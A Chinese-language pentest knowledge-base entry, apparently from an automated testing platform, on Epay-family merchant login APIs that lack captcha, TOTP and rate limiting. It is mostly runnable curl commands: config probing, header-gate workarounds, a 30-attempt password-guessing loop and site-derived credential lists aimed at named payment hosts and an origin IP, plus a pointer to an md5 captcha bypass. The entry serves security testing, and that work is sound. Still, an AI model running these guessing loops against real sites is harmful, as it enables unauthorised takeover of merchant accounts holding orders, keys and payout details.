# Epay 系 Vue3 SPA 商户端 /user/auth/login：无图形码 / 无 TOTP / 无失败计数 / 无频率限制

> 与 kb#27611（Epay 族 Geetest offline 降级可 md5(challenge) 穿透）的分工：
> - **本条**：登录面**根本没有**人机门（服务端自报 captcha_open_login=false），请求不带 geetest_* 也直接进口令比对；且无锁定/无限速。
> - kb#27611：验证码**存在且参与校验**，但校验是 offline 等值比对，可用本地 md5 穿透。
> 打同一族目标时先跑本节第 1、2 步分流，别把两种形态混为一谈。
>
> 已并入三个实例：task#217 fe.i6ls.com（22 发）、task#218 fe.i6ls.com（30 发）、task#218 pay.clygen.com（30 发，finding 3116）。

## 前置
- 目标为 Epay/彩虹易支付系的 **Vue3 SPA 商户端**（与 PHP 面板 `/user/ajax.php` 形态不同，登录走纯 JSON API）。
- 零账号 / 零 Cookie 起步；一个已知或自造的商户用户名（用于定向验证）。
- **判据修正（本族群最关键的一点）**：失败**永不是 401**，恒为 `HTTP 200 + body {"code":400,"msg":"用户名或密码不正确！"}`。把 401 当失败判据会全盘误判。
- 通道：`curl -sk --noproxy '*'` 直连（走平台 mitm 代理该域常 TLS EOF，curl 返回 000 = 全阴性假结论）；桌面 Chrome UA；串行 ≥1.5s；口令类仅做弱凭据/频控验证（单入口 ≤50 次、≤5 分钟），禁止字典与并发压测。

## 复现

```bash
H='https://<epay-merchant-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
J='Content-Type: application/json'
X='X-Requested-With: XMLHttpRequest'
O="Origin: $H"
```

### 0) 架构判定：一发区分新版 SPA 与老 PHP 面板
```bash
curl -sk --noproxy '*' "$H/user/" | head -c 200
# <div id="app"></div> + static/assets/index-<hash>.js  ⇒ 本条（Vue3 SPA，走 /user/<module>/<action>）
# login.php / reg.php 传统模板                    ⇒ 转 kb#27611 的 PHP 面板变体
```

### 1) 服务端自报对抗措施开关（零凭据，最省事的一步）
```bash
curl -sS -k --noproxy '*' "$H/user/auth/sysinfo" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/login" -H "$O"
# 200 / ~766B
# {"code":200,"msg":"ok","data":{"sitename":"<站点名>","public_key":"MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A...(RSA-2048)",
#   "reg":true,"reg_pay":false,"login_key":true,
#   "captcha_open_login":false,   ← 登录面无图形码
#   "verifytype":1,"login_code":false,  ← 无登录码
#   "totp_open":false}}           ← 无 TOTP
```
三键全 false ⇒ 该登录面**设计上就没有**任何自动化对抗。
`public_key` 是给前端做 RSA 加密口令用的；`enc=0` 时服务端收明文，便于契约验证。
**注意 Referer 门**：部分实例（pay.clygen.com）要求同域 `Referer`，否则 200/30B `{"code":403,"msg":"Forbidden"}`（详见 kb#28400）。

### 2) 对照：取挑战能力存在但登录面不消费
```bash
curl -sS -k --noproxy '*' "$H/user/common/captcha" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/login" -H "$O"
# 200 {"success":0,"gt":"e10adc3949ba59abbe56e057f20f883e","version":0,"challenge":"<每次随机32hex>"}
# success=0 / gt=e10adc...(=md5("123456") 常量) / version=0 ⇒ Geetest offline 降级形态
# 关键：能力在，但下面第 3 步证明登录面根本不带 geetest_* 也能过
```

### 3) 越验证码层的判定：不带任何 geetest_* 直进口令比对
```bash
curl -sS -k --noproxy '*' -X POST "$H/user/auth/login" \
  -H "$J" -H "$X" -H "Referer: $H/user/login" -H "$O" \
  -d '{"type":1,"user":"probe_<rand>","pass":"<随机错误口令>","enc":"0","remember":false}'
# 200 / 51B  {"code":400,"msg":"用户名或密码不正确！"}
#    ⇒ 落到「口令比对」文案 = 验证码门不存在（本条成立）
# 若回 200「验证失败，请重新验证 / 验证加载失败」⇒ 验证码真实参与，转 kb#27611 用 md5(challenge) 穿透
```

### 4) 空体契约标定（确认接口可用、未被 WAF/429 拦）
```bash
curl -sS -k --noproxy '*' -X POST "$H/user/auth/login" -H "$J" -H "$X" -d '{}'
# 200 / 71B {"code":400,"msg":"请确保各项不能为空"}
# 字段名契约：user / pass / type / enc / remember
```

### 5) 失败基线 3 发（先确认响应逐字节稳定）
```bash
curl -sk --noproxy '*' -A "$UA" -D hdr.txt -o b1.txt -X POST "$H/user/auth/login" \
  -H "$J" -H "$X" -H "$O" \
  -d '{"type":1,"user":"<已存在用户名>","pass":"WrongPass!2026Xq","enc":"0","remember":true}'
wc -c b1.txt; md5sum b1.txt; grep -iE '^(http|set-cookie|retry-after)' hdr.txt
# 期望：HTTP 200 / 固定 md5 / {"code":400,"msg":"用户名或密码不正确！"}
#      无 Set-Cookie、无 429、无 Retry-After
```

### 6) 频控 / 锁定探测：同一用户名串行 17~30 发不同错口令
```bash
for i in $(seq 1 30); do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -w "%{http_code} %{size_download}\n" -X POST "$H/user/auth/login" \
    -H "$J" -H "$X" -H "$O" \
    -d "{\"type\":1,\"user\":\"<已存在用户名>\",\"pass\":\"WrongPass!2026Xq$i\",\"enc\":\"0\",\"remember\":true}"
  sleep 3
done
# 期望：30/30 全为 200 + 同字节数 + 同一 md5；零 429、零账号锁定、零验证码挑战、零 WAF 403
```

### 7) 多账号横向对比（可选，用于排除「只对单一账号无锁定」）
30 组以内用**站点派生**候选（品牌名/站点名/常见运维账号 × 少量常见口令后缀）串行投递，
统计 HITS / ANOM 两项即可；**不要**加载外部字典、不要并发。历史实测：fe.i6ls 30/30、pay.clygen 30/30 全同形，HITS=0、ANOM=0。

### 8) 对照：证明缺口只在凭据侧，不是全站无鉴权
```bash
curl -sS -k --noproxy '*' "$H/user/auth/checkLogin" \
  -H "$X" -H "Referer: $H/user/" -H "$O"
# 200 {"code":200,"msg":"ok","data":{"isLogin":false}}

curl -sS -k --noproxy '*' "$H/user/account/userinfo" \
  -H "$X" -H "Referer: $H/user/" -H "$O"
# fe.i6ls：200 / 35B {"code":401,"msg":"login required"}  ⇒ 会话中间件真实生效
# clygen：302 Location: ./                            ⇒ 同样是真会话门（详见 kb#28400）
```

### 9) 同站不对称对照（必须做，本族群最有价值的判据）
```bash
# Epay 新版 SPA 的 /admin/auth/login 常带 5 次失败锁定
curl -sk --noproxy '*' -c cj.txt -b cj.txt -X POST "$H/admin/auth/login" \
  -H "$J" -H "$X" --data-raw '{"username":"admin","password":"WrongPass!2026Xq"}'
# pay.clygen.com 实测：前 4 发「用户名或密码错误，你还可以尝试N次」，第 5 发
#   {"code":400,"msg":"多次登录失败，暂时禁止登录。可删除 runtime/admin_login.lock 文件解除限制"}
#   ⇒ 同一部署：后台有锁、商户端零对抗 = 漏配而非整站无防护（锁定细节与 PHPSESSID 载体见 kb#28400 §7）
```

## 判据
- **命中**：连续 17~30 发失败，响应状态码/字节数/md5 **逐字节同形**，全程无 429、无 `Retry-After`、无账号冻结文案、无验证码升级。
- **必须同时满足三条**：① 次数足够（≥15）；② 响应同形（排除"错误文案随次数变化"的软锁定）；③ 无任何节流头。
- **加强判据**：`/user/auth/sysinfo` 的 `captcha_open_login` / `totp_open` / `login_code` 全为 false，且不带 `geetest_*` 的登录请求落到口令比对文案 —— 这是**设计缺失**，比"验证码可绕过"更彻底。
- **辅助判据**：同站 `/admin/auth/login` 有锁而 `/user/auth/login` 无锁 ⇒ 明确是商户端漏配，可提高结论可信度。
- **不算命中**：出现 429 / 锁定文案 / 验证码要求 / 响应体随次数变化 → 有防护，停止。
- **定级**：该类缺陷通性 medium（无限速在线口令验证面）；若本次未命中任何账号、未取得会话，单次发现如实收窄为 low（finding 3116 即如此定级）。

## 影响
- 验证者可对已知或猜得的商户用户名做无成本、无限速的在线口令验证，成功后进入商户后台（订单、密钥、结算信息）。
- 无账号锁定 → 不存在"试错成本"，也不存在"定向锁死管理员"的反向风险。
- `reg:true`（商户自助注册开放）时，该面就是"商户后台"这一低成本入口；`reg:false`（clygen）时仍需先获得用户名，危害面小于前者。

## 常见假阴性 / 坑
1. **用 401 当失败判据 → 全阴**：本族群恒 200 + `{"code":400}`；必须先打 3 发基线看清楚。
2. 漏 `Content-Type: application/json` 或 `X-Requested-With: XMLHttpRequest`：返回 2020B 自定义 404 页（该站 `sha256 aad9a319...` 基线），会被误判"接口不存在" —— 404 基线必须事先标定。
3. 漏 `Origin`：部分实例直接 403/空体。
4. **漏同域 `Referer`**：clygen 实例（及 `/user/auth/sysinfo`）会回 200/30B `{"code":403,"msg":"Forbidden"}`，被误判成"没接口/被拒"。判据是 `parse_url(Referer)['host'] === HTTP_HOST`。
5. 走代理：该域对平台 mitm 代理常 TLS EOF，curl 返回 000 → 必须 `--noproxy '*'`。
6. 用户名不存在时响应可能与存在时同形（防枚举做得好），这不影响"无频控"结论，但会影响"用户名是否存在"的判断，别混为一谈。
7. 把"网关层没拦"当成"应用层没拦"：必须看应用层 JSON 响应（`code:400`），不是 CDN 的 200 HTML。
8. **看见 `/user/common/captcha` 有返回就认定"有验证码门"**：本条目标该接口也回 gt/challenge，但登录面不消费它 —— 必须做"不带 geetest_* 是否翻到口令文案"的对照。
9. **把 sysinfo 的 false 当成唯一证据**：配置自报可能与实际不符，必须用第 3/6 步的实发请求交叉验证。
10. **跨站比字节数会误判**：fe.i6ls 失败体 31B/51B，pay.clygen 74B（含中文 msg）+ 空体 71B。判据看 http_code + 字面/md5，不是固定字节数。

## 横向复用
- Epay 系存在两套商户端：PHP 面板（`/user/ajax.php?act=login`）与 Vue3 SPA（本条的 `/user/auth/login`）。两套防护强度经常不一致，同一站要分别验证。
- 同类判据可套用到任何"失败恒 200 + 业务 code"的 JSON 登录接口。
- 同族实例分歧点：`ez.cbshs.com` 登录面验证码**真实参与**但可 md5 穿透（kb#27611 实例 D）；本条目标登录面**完全不参与** —— 同为"可无限尝试"，但修复建议不同（前者修 offline 校验，后者补门）。
- pay.clygen.com 的额外价值：同部署 `/admin/auth/login` 有 5 次锁（kb#28400 §7）⇒ 可拿来做「后台有锁 / 商户端无锁」的不对称对照样本。

## 实例证据汇总（clygen / finding 3116，2026-11-12 16:24–16:31 UTC）
- 目标 `https://pay.clygen.com/user/auth/login`，源站 209.236.112.246（DNS 直连即源站，无 CDN）
- 前置：`Referer: https://pay.clygen.com/user/` + `Content-Type: application/json`
- `GET /user/auth/sysinfo`（Referer: `https://pay.clygen.com/`）→ 200/544B
  `{"code":200,"data":{"captcha_open_login":false,"totp_open":false,"login_code":false,"verifytype":0,"login_key":true,"reg":false}}`
- `POST {}` → 200/71B `{"code":400,"msg":"请确保各项不能为空"}`
- `POST {"user":"clygen","pass":"clygen123","type":1,"enc":"0","remember":false}` → 200/74B `{"code":400,"msg":"用户名或密码不正确！"}`
- 30 组站点派生候选（clygen/pay/epay/coin/qiufeng/admin/merchant × admin123/123456/2026/Clygen@2026/Pay@2026/qiufeng123/epay123/Admin@2026…）串行 sleep 3，约 90s：
  30/30 全 200/74B 逐字节同形，零 429、零锁定、零验证码升级，HITS=0
- 同站 `/admin/auth/login` 第 5 发即锁定并回吐 `runtime/admin_login.lock`（kb#28400 §7）
- 全程零写动作、零账号命中、未做字典强度验证与并发